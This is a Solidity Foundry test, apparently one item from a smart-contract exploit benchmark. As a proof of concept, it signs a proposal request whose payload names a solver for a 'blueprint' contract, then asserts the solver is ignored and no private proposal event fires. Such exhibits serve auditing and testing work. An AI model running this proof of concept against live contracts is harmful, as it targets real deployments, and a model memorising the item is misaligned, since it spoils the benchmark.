// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import {Vm} from "forge-std/Vm.sol";

contract Exploit_273_L06_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("broken_invariant", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);
        _attacker(relayer);

        bytes32 pid = bytes32(uint256(0x1234567890));
        // base64 payload embedding a chosen solver address
        string memory base64RecParam = "eyJzb2x2ZXIiOiIweGRlYWQiLCJkYXRhIjoieHl6In0=";
        string memory serverURL = "https://app.crestal.network";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, base64RecParam, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.recordLogs();
        vm.prank(relayer);
        blueprint.createProjectIDAndProposalRequestWithSig(pid, base64RecParam, serverURL, sig);
        Vm.Log[] memory logs = vm.getRecordedLogs();

        bytes32 publicEventSig =
            keccak256("RequestProposal(bytes32,address,bytes32,string,string)");
        bytes32 privateEventSig =
            keccak256("RequestPrivateProposal(bytes32,address,address,bytes32,string,string)");
        bool publicEmitted = false;
        bool privateEmitted = false;
        for (uint256 i = 0; i < logs.length; i++) {
            if (logs[i].topics[0] == publicEventSig) publicEmitted = true;
            if (logs[i].topics[0] == privateEventSig) privateEmitted = true;
        }

        // Invariant broken: a proposal request embedding a solver address is
        // still treated as public; no private proposal request can be created.
        assertTrue(publicEmitted, "public proposal not emitted");
        assertFalse(privateEmitted, "RequestPrivateProposal emitted - feature works");

        // The project's proposedSolverAddr is never set by a proposal request:
        // the solver embedded in the signed payload is silently ignored.
        (address proposedSolver,,) = blueprint.getProjectInfo(pid);
        assertEq(proposedSolver, dummyAddress, "solver was recorded - feature works");
    }
}
